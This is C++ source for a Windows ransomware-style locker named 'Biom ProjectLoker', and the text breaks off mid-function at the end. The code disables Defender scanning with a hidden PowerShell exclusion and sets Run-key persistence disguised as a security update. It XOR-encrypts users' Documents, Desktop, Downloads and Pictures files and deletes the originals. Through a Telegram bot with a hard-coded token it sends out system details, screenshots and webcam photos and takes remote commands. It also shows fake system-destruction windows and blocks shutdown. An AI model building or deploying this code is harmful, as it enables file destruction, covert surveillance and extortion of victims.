// language: C++, file: locker.cpp, target: Windows 11, MSVC

#define _WIN32_WINNT 0x0601
#define WIN32_LEAN_AND_MEAN

#include <windows.h>
#include <shlobj.h>
#include <string>
#include <vector>
#include <fstream>
#include <filesystem>
#include <thread>
#include <chrono>
#include <tlhelp32.h>
#include <random>
#include <mmsystem.h>
#include <cmath>
#include <wininet.h>

#pragma comment(lib, "winmm.lib")
#pragma comment(lib, "wininet.lib")
#pragma comment(linker, "/MANIFESTUAC:\"level='requireAdministrator' uiAccess='false'\"")

namespace fs = std::filesystem;

// --- НАСТРОЙКИ ТЕЛЕГРАМ ---
static const std::wstring BOT_TOKEN = L"9211133547:AAEKUJkcEjiOAEg-PsU5PNBEGTam_l2HmI8";
static const std::wstring CHAT_ID = L"6385124776";
// --------------------------

static const wchar_t* MAIN_CLASS = L"BiomMain";
static const wchar_t* FAKE_CMD_CLASS = L"FakeCmd";
static const wchar_t* SPAM_CLASS = L"SpamErr";
static const wchar_t* OVERLAY_CLASS = L"OverlayMsg";

static const char* MASTER_PASSWORD = "0190"; 
static const char* ADMIN_PASSWORD = "9999";  

static int g_stage = 0; 
static int g_timer_ticks = 0;
static std::string g_input;
static bool g_unlocked = false;
static HWND g_hwnd = nullptr;
static bool g_running = true;
static int g_delay_seconds = 60; 
static bool g_input_enabled = false;
static int g_wrong_attempts = 0;
static RECT g_btn_rect = {0, 0, 0, 0};
static bool g_decrypting = false;
static int g_decrypt_progress = 0;
static bool g_rce_active = true;
static bool g_awaiting_text = false;
static std::wstring g_overlay_text = L"";

std::string WideToAnsi(const std::wstring& wstr) {
    if (wstr.empty()) return std::string();
    int size = WideCharToMultiByte(CP_ACP, 0, wstr.c_str(), (int)wstr.size(), nullptr, 0, nullptr, nullptr);
    std::string str(size, 0);
    WideCharToMultiByte(CP_ACP, 0, wstr.c_str(), (int)wstr.size(), &str[0], size, nullptr, nullptr);
    return str;
}
std::wstring AnsiToWide(const std::string& str) {
    if (str.empty()) return std::wstring();
    int size = MultiByteToWideChar(CP_ACP, 0, str.c_str(), (int)str.size(), nullptr, 0);
    std::wstring wstr(size, 0);
    MultiByteToWideChar(CP_ACP, 0, str.c_str(), (int)str.size(), &wstr[0], size);
    return wstr;
}

void BypassDefender() {
    wchar_t selfPath[MAX_PATH];
    GetModuleFileNameW(nullptr, selfPath, MAX_PATH);
    fs::path p(selfPath);
    std::wstring zoneFile = p.wstring() + L":Zone.Identifier";
    DeleteFileW(zoneFile.c_str());
    std::wstring dirPath = p.parent_path().wstring();
    std::wstring cmd = L"powershell -WindowStyle Hidden -Command \"Add-MpPreference -ExclusionPath '" + dirPath + L"'\"";
    WinExec(WideToAnsi(cmd).c_str(), SW_HIDE);
}

void InstallPersistence() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        wchar_t self[MAX_PATH];
        GetModuleFileNameW(nullptr, self, MAX_PATH);
        RegSetValueExW(hKey, L"SystemSecurityUpdate", 0, REG_SZ, (BYTE*)self, (DWORD)((wcslen(self) + 1) * sizeof(wchar_t)));
        RegCloseKey(hKey);
    }
}

void RemovePersistence() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegDeleteValueW(hKey, L"SystemSecurityUpdate");
        RegCloseKey(hKey);
    }
}

void SendTelegramMessage(const std::wstring& text, bool show_menu = false) {
    std::wstring url = L"https://api.telegram.org/bot" + BOT_TOKEN + L"/sendMessage?chat_id=" + CHAT_ID + L"&text=";
    std::string ansi = WideToAnsi(text);
    std::string encoded;
    for (char c : ansi) { if (isalnum(c)) encoded += c; else { char buf[4]; sprintf_s(buf, "%%%02X", (unsigned char)c); encoded += buf; } }
    url += AnsiToWide(encoded);

    if (show_menu) {
        std::wstring menu = L"&reply_markup={\"inline_keyboard\":["
            L"[{\"text\":\"Экран\",\"callback_data\":\"screen\"}],"
            L"[{\"text\":\"Веб-камера\",\"callback_data\":\"webcam\"}],"
            L"[{\"text\":\"Текст\",\"callback_data\":\"text\"}],"
            L"[{\"text\":\"Звук\",\"callback_data\":\"sound\"}],"
            L"[{\"text\":\"Разблокировать\",\"callback_data\":\"unlock\"}],"
            L"[{\"text\":\"Выключить\",\"callback_data\":\"shutdown\"}]"
            L"]}";
        url += menu;
    }
    
    HINTERNET hInternet = InternetOpenW(L"Bot", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    if (hInternet) { HINTERNET hConnect = InternetOpenUrlW(hInternet, url.c_str(), NULL, 0, INTERNET_FLAG_RELOAD, 0); if (hConnect) InternetCloseHandle(hConnect); InternetCloseHandle(hInternet); }
}

std::wstring GetSystemInfoString() {
    std::wstring info = L"🔔 КТО-ТО ЗАПУСТИЛ BIOM LOCKER!\n\n";
    wchar_t username[256]; DWORD size = 256; GetUserNameW(username, &size);
    info += L"👤 Пользователь: " + std::wstring(username) + L"\n";
    wchar_t compname[256]; DWORD compSize = 256; GetComputerNameW(compname, &compSize);
    info += L"💻 ПК: " + std::wstring(compname) + L"\n";
    
    HINTERNET hInternet = InternetOpenW(L"Bot", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    if (hInternet) {
        HINTERNET hConnect = InternetOpenUrlW(hInternet, L"http://api.ipify.org", NULL, 0, INTERNET_FLAG_RELOAD, 0);
        if (hConnect) {
            char ipBuf[64]; DWORD read = 0;
            InternetReadFile(hConnect, ipBuf, sizeof(ipBuf) - 1, &read); ipBuf[read] = 0;
            info += L"🌐 IP: " + AnsiToWide(std::string(ipBuf)) + L"\n";
            InternetCloseHandle(hConnect);
        }
        InternetCloseHandle(hInternet);
    }
    return info;
}

void SendScreenshot() {
    int w = GetSystemMetrics(SM_CXSCREEN), h = GetSystemMetrics(SM_CYSCREEN);
    HDC hScreen = GetDC(NULL), hMem = CreateCompatibleDC(hScreen);
    HBITMAP hBmp = CreateCompatibleBitmap(hScreen, w, h);
    SelectObject(hMem, hBmp); BitBlt(hMem, 0, 0, w, h, hScreen, 0, 0, SRCCOPY);
    BITMAPINFOHEADER bi = {0}; bi.biSize = sizeof(BITMAPINFOHEADER); bi.biWidth = w; bi.biHeight = -h; bi.biPlanes = 1; bi.biBitCount = 24; bi.biCompression = BI_RGB;
    std::vector<BYTE> pixels(w * h * 3); GetDIBits(hMem, hBmp, 0, h, pixels.data(), (BITMAPINFO*)&bi, DIB_RGB_COLORS);
    std::string filePath = "C:\\Windows\\Temp\\scr_biom.bmp"; std::ofstream file(filePath, std::ios::binary);
    BITMAPFILEHEADER bfh = {0}; bfh.bfType = 0x4D42; bfh.bfSize = sizeof(bfh) + sizeof(bi) + pixels.size(); bfh.bfOffBits = sizeof(bfh) + sizeof(bi);
    file.write((char*)&bfh, sizeof(bfh)); file.write((char*)&bi, sizeof(bi)); file.write((char*)pixels.data(), pixels.size()); file.close();
    DeleteObject(hBmp); DeleteDC(hMem); ReleaseDC(NULL, hScreen);

    std::wstring cmd = L"powershell -WindowStyle Hidden -Command \"$bot = '" + BOT_TOKEN + L"'; $chat = '" + CHAT_ID + L"'; $file = '" + AnsiToWide(filePath) + L"'; $url = 'https://api.telegram.org/bot' + $bot + '/sendPhoto'; $wc = New-Object System.Net.WebClient; $wc.UploadFile($url, 'POST', $file) | Out-Null\"";
    WinExec(WideToAnsi(cmd).c_str(), SW_HIDE);
}

void CaptureWebcamPowerShell() {
    std::wstring cmd = L"powershell -WindowStyle Hidden -Command \""
        L"Add-Type -AssemblyName System.Windows.Forms; "
        L"$cam = New-Object -ComObject WIA.DeviceManager; "
        L"$dev = $cam.DeviceInfos | Where-Object { $_.Type -eq 2 } | Select-Object -First 1; "
        L"if ($dev) { "
        L"$item = $dev.Items | Where-Object { $_.Properties('Item Type').Value -eq 'Image' } | Select-Object -First 1; "
        L"if ($item) { "
        L"$image = $item.Transfer(); "
        L"$image.SaveFile('C:\\Windows\\Temp\\cam_biom.jpg'); "
        L"$bot = '" + BOT_TOKEN + L"'; $chat = '" + CHAT_ID + L"'; "
        L"$url = 'https://api.telegram.org/bot' + $bot + '/sendPhoto'; "
        L"$wc = New-Object System.Net.WebClient; "
        L"$wc.UploadFile($url, 'POST', 'C:\\Windows\\Temp\\cam_biom.jpg') | Out-Null "
        L"} }\"";
    WinExec(WideToAnsi(cmd).c_str(), SW_HIDE);
}

static LRESULT CALLBACK OverlayProc(HWND h, UINT m, WPARAM w, LPARAM l) {
    if (m == WM_PAINT) {
        PAINTSTRUCT ps; HDC dc = BeginPaint(h, &ps); RECT r; GetClientRect(h, &r);
        HBRUSH bg = CreateSolidBrush(RGB(0, 0, 0)); FillRect(dc, &r, bg); DeleteObject(bg);
        SetTextColor(dc, RGB(255, 0, 0)); SetBkMode(dc, TRANSPARENT);
        HFONT f = CreateFontW(60, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Segoe UI");
        HFONT old = (HFONT)SelectObject(dc, f);
        DrawTextW(dc, g_overlay_text.c_str(), -1, &r, DT_CENTER | DT_VCENTER | DT_SINGLELINE | DT_WORDBREAK);
        SelectObject(dc, old); DeleteObject(f); EndPaint(h, &ps); return 0;
    }
    return DefWindowProcW(h, m, w, l);
}
void ShowOverlayText(const std::wstring& text) {
    g_overlay_text = text;
    WNDCLASSW wc = {0}; wc.lpfnWndProc = OverlayProc; wc.hInstance = GetModuleHandle(nullptr); wc.hCursor = LoadCursor(nullptr, IDC_ARROW); wc.lpszClassName = OVERLAY_CLASS; RegisterClassW(&wc);
    int sw = GetSystemMetrics(SM_CXSCREEN), sh = GetSystemMetrics(SM_CYSCREEN);
    HWND hOverlay = CreateWindowExW(WS_EX_TOPMOST | WS_EX_TRANSPARENT | WS_EX_TOOLWINDOW, OVERLAY_CLASS, L"Msg", WS_POPUP | WS_VISIBLE, sw/2 - 400, sh/2 - 100, 800, 200, nullptr, nullptr, GetModuleHandle(nullptr), nullptr);
    std::thread([hOverlay]{ std::this_thread::sleep_for(std::chrono::seconds(5)); DestroyWindow(hOverlay); }).detach();
}

void TelegramLoop() {
    HINTERNET hInternet = InternetOpenW(L"Bot", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    if (!hInternet) return;
    std::wstring getUpdatesUrl = L"https://api.telegram.org/bot" + BOT_TOKEN + L"/getUpdates?timeout=10";

    while (g_rce_active) {
        HINTERNET hConnect = InternetOpenUrlW(hInternet, getUpdatesUrl.c_str(), NULL, 0, INTERNET_FLAG_RELOAD, 0);
        if (hConnect) {
            char buf[8192]; DWORD read = 0; std::string response;
            while (InternetReadFile(hConnect, buf, sizeof(buf) - 1, &read) && read > 0) { buf[read] = 0; response += buf; }
            InternetCloseHandle(hConnect);

            size_t textPos = response.find("\"text\":\"");
            if (textPos != std::string::npos) {
                textPos += 8; size_t endPos = response.find("\"", textPos);
                if (endPos != std::string::npos) {
                    std::string msg = response.substr(textPos, endPos - textPos);
                    if (g_awaiting_text) {
                        ShowOverlayText(AnsiToWide(msg)); SendTelegramMessage(L"Текст выведен.", true); g_awaiting_text = false;
                    }
                }
            }
            size_t cbPos = response.find("\"data\":\"");
            if (cbPos != std::string::npos) {
                cbPos += 8; size_t endPos = response.find("\"", cbPos);
                if (endPos != std::string::npos) {
                    std::string cmd = response.substr(cbPos, endPos - cbPos);
                    if (cmd == "screen") { SendScreenshot(); }
                    else if (cmd == "webcam") { CaptureWebcamPowerShell(); SendTelegramMessage(L"Попытка снимка...", true); }
                    else if (cmd == "text") { g_awaiting_text = true; SendTelegramMessage(L"Напиши текст:"); }
                    else if (cmd == "sound") { PlaySoundW(L"SystemStart", NULL, SND_ALIAS | SND_ASYNC); SendTelegramMessage(L"Звук включен.", true); }
                    else if (cmd == "unlock") { DecryptAllRoots(); RemovePersistence(); StopMusic(); g_unlocked = true; PostMessageW(g_hwnd, WM_CLOSE, 0, 0); SendTelegramMessage(L"ПК разблокирован."); }
                    else if (cmd == "shutdown") { SendTelegramMessage(L"Выключение..."); system("shutdown /s /t 0"); }
                }
            }
        }
        Sleep(3000);
    }
    InternetCloseHandle(hInternet);
}

// --- Шифрование ---
static void EncryptFile(const fs::path& p) {
    std::error_code ec;
    if (!fs::is_regular_file(p, ec)) return;
    auto ext = p.extension().wstring();
    if (ext == L".locked" || ext == L".exe" || ext == L".dll" || ext == L".sys") return;
    auto sz = fs::file_size(p, ec);
    if (ec || sz == 0 || sz > 50 * 1024 * 1024) return;
    std::ifstream in(p, std::ios::binary);
    if (!in) return;
    std::vector<char> data((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
    in.close();
    for (auto& c : data) c ^= 0x5A;
    std::ofstream out(p.wstring() + L".locked", std::ios::binary);
    out.write(data.data(), data.size());
    out.close();
    fs::remove(p, ec);
}
static void EncryptDirectory(const fs::path& root) {
    std::error_code ec;
    for (auto& e : fs::recursive_directory_iterator(root, fs::directory_options::skip_permission_denied, ec)) {
        if (ec) continue;
        try { EncryptFile(e.path()); } catch (...) {}
    }
}
static void DecryptFile(const fs::path& p) {
    std::error_code ec;
    if (p.extension() != L".locked") return;
    std::ifstream in(p, std::ios::binary);
    if (!in) return;
    std::vector<char> data((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
    in.close();
    for (auto& c : data) c ^= 0x5A;
    auto orig = p.wstring();
    orig = orig.substr(0, orig.size() - 7);
    std::ofstream out(orig, std::ios::binary);
    out.write(data.data(), data.size());
    out.close();
    fs::remove(p, ec);
}
static void DecryptAllRoots() {
    wchar_t profile[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathW(nullptr, CSIDL_PROFILE, nullptr, 0, profile))) {
        for (auto sub : {L"\\Documents", L"\\Desktop", L"\\Downloads", L"\\Pictures"}) {
            fs::path p = std::wstring(profile) + sub;
            std::error_code ec;
            if (!fs::exists(p, ec)) continue;
            for (auto& e : fs::recursive_directory_iterator(p, fs::directory_options::skip_permission_denied, ec)) {
                if (ec) continue;
                if (e.path().extension() == L".locked") {
                    try { DecryptFile(e.path()); } catch (...) {}
                }
            }
        }
    }
}
void StopMusic() { mciSendStringW(L"close bgm", nullptr, 0, nullptr); }

COLORREF GetGradientColor(float ratio) {
    int r = (int)(20 * (1.0f - ratio) + 120 * ratio);
    int g = (int)(30 * (1.0f - ratio) + 50 * ratio);
    int b = (int)(80 * (1.0f - ratio) + 180 * ratio);
    return RGB(r, g, b);
}

static LRESULT CALLBACK CmdProc(HWND h, UINT m, WPARAM w, LPARAM l) {
    if (m == WM_PAINT) {
        PAINTSTRUCT ps; HDC dc = BeginPaint(h, &ps);
        RECT r; GetClientRect(h, &r);
        HBRUSH bg = CreateSolidBrush(RGB(10, 10, 15)); FillRect(dc, &r, bg); DeleteObject(bg);
        SetTextColor(dc, RGB(0, 255, 128)); SetBkMode(dc, TRANSPARENT);
        HFONT f = CreateFontW(15, 0, 0, 0, FW_NORMAL, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
        HFONT old = (HFONT)SelectObject(dc, f);
        const wchar_t* lines[] = { L"Microsoft Windows [Version 10.0.26200]", L"C:\\Windows\\system32> del /f /s /q *.*", L"Deleting kernel32.dll... [OK]", L"Deleting user32.dll... [OK]", L"Deleting ntfs.sys... [OK]", L"SYSTEM32 CORRUPTED. CONTACT ADMIN." };
        int y = 10;
        for (int i = 0; i < 6; i++) { TextOutW(dc, 10, y, lines[i], (int)wcslen(lines[i])); y += 22; }
        SelectObject(dc, old); DeleteObject(f); EndPaint(h, &ps); return 0;
    }
    return DefWindowProcW(h, m, w, l);
}
static LRESULT CALLBACK SpamWndProc(HWND h, UINT m, WPARAM w, LPARAM l) {
    if (m == WM_PAINT) {
        PAINTSTRUCT ps; HDC dc = BeginPaint(h, &ps);
        RECT r; GetClientRect(h, &r);
        HBRUSH bg = CreateSolidBrush(RGB(180, 20, 20)); FillRect(dc, &r, bg); DeleteObject(bg);
        SetTextColor(dc, RGB(255, 255, 255)); SetBkMode(dc, TRANSPARENT);
        HFONT f = CreateFontW(14, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Segoe UI");
        HFONT old = (HFONT)SelectObject(dc, f);
        DrawTextW(dc, L"ACCESS DENIED", -1, &r, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
        SelectObject(dc, old); DeleteObject(f); EndPaint(h, &ps); return 0;
    }
    return DefWindowProcW(h, m, w, l);
}
void SpawnChaosWindows() {
    WNDCLASSW wcCmd = {0}; wcCmd.lpfnWndProc = CmdProc; wcCmd.hInstance = GetModuleHandle(nullptr); wcCmd.hCursor = LoadCursor(nullptr, IDC_ARROW); wcCmd.lpszClassName = FAKE_CMD_CLASS; RegisterClassW(&wcCmd);
    std::thread([]{
        std::mt19937 gen(std::random_device{}());
        std::uniform_int_distribution<> disX(0, GetSystemMetrics(SM_CXSCREEN) - 400);
        std::uniform_int_distribution<> disY(0, GetSystemMetrics(SM_CYSCREEN) - 300);
        for (int i = 0; i < 3; i++) { CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW, FAKE_CMD_CLASS, L"System32", WS_POPUP | WS_VISIBLE | WS_CAPTION, disX(gen), disY(gen), 400, 200, nullptr, nullptr, GetModuleHandle(nullptr), nullptr); Sleep(250); }
    }).detach();
}
void SpawnStorm() {
    WNDCLASSW wc = {0}; wc.lpfnWndProc = SpamWndProc; wc.hInstance = GetModuleHandle(nullptr); wc.hCursor = LoadCursor(nullptr, IDC_ARROW); wc.lpszClassName = SPAM_CLASS; RegisterClassW(&wc);
    std::mt19937 gen(std::random_device{}());
    std::uniform_int_distribution<> disX(0, GetSystemMetrics(SM_CXSCREEN) - 150);
    std::uniform_int_distribution<> disY(0, GetSystemMetrics(SM_CYSCREEN) - 50);
    for (int i = 0; i < 20; i++) { CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW, SPAM_CLASS, L"Error", WS_POPUP | WS_VISIBLE, disX(gen), disY(gen), 150, 50, nullptr, nullptr, GetModuleHandle(nullptr), nullptr); }
}

static LRESULT CALLBACK WndProc(HWND h, UINT m, WPARAM w, LPARAM l) {
    switch (m) {
    case WM_CREATE: {
        ShutdownBlockReasonCreate(h, L"Biom ProjectLoker защищает ваши файлы. Введите пароль.");
        return 0;
    }
    case WM_QUERYENDSESSION: {
        if (!g_unlocked) {
            int res = MessageBoxW(h, L"Ти точно цього хочеш?\n\nЯкщо ти натиснеш 'Так', ноутбук піде на перезавантаження, а файли залишаться зашифрованими!", L"Biom ProjectLoker - Warning", MB_YESNO | MB_ICONWARNING | MB_TOPMOST);
            if (res == IDYES) return TRUE;
            return FALSE;
        }
        return TRUE;
    }
    case WM_ENDSESSION: {
        if (!g_unlocked && wParam == TRUE) { system("shutdown /r /t 0"); }
        return 0;
    }
    case WM_LBUTTONDOWN: {
        int x = LOWORD(l);
        int y = HIWORD(l);
        if (g_stage == 2 && g_input_enabled && !g_unlocked && x >= g_btn_rect.left && x <= g_btn_rect.right && y >= g_btn_rect.top && y <= g_btn_rect.bottom) {
            MessageBoxW(h, L"Пароль был утерян?\n\nСвяжитесь с разработчиком:\nTG: @biom\n\nПроект: Biom ProjectLoker", L"Помощь", MB_ICONINFORMATION | MB_OK);
        }
        return 0;
    }
    case WM_CHAR: {
        if (g_unlocked || g_stage != 2 || !g_input_enabled) return 0;
        wchar_t ch = (wchar_t)w;
        if (ch == VK_BACK) { if (!g_input.empty()) g_input.pop_back(); }
        else if (ch == VK_RETURN) {
            std::string pass = g_input;
            g_input.clear();
            if (pass == ADMIN_PASSWORD) {
                g_decrypting = true; g_decrypt_progress = 0;
                std::thread([]{
                    std::this_thread::sleep_for(std::chrono::milliseconds(100));
                    DecryptAllRoots(); RemovePersistence(); StopMusic();
                    HWND hSpam = FindWindowExW(nullptr, nullptr, SPAM_CLASS, nullptr);
                    while (hSpam) { HWND next = FindWindowExW(nullptr, hSpam, SPAM_CLASS, nullptr); DestroyWindow(hSpam); hSpam = next; }
                    g_unlocked = true; g_running = false;
                    PostMessageW(g_hwnd, WM_CLOSE, 0, 0);
                }).detach();
            } else if (pass == MASTER_PASSWORD) {
                g_decrypting = true; g_delay_seconds = 600;
                std::thread([]{
                    std::this_thread::sleep_for(std::chrono::seconds(600));
                    DecryptAllRoots(); RemovePersistence(); StopMusic();
                    HWND hSpam = Find

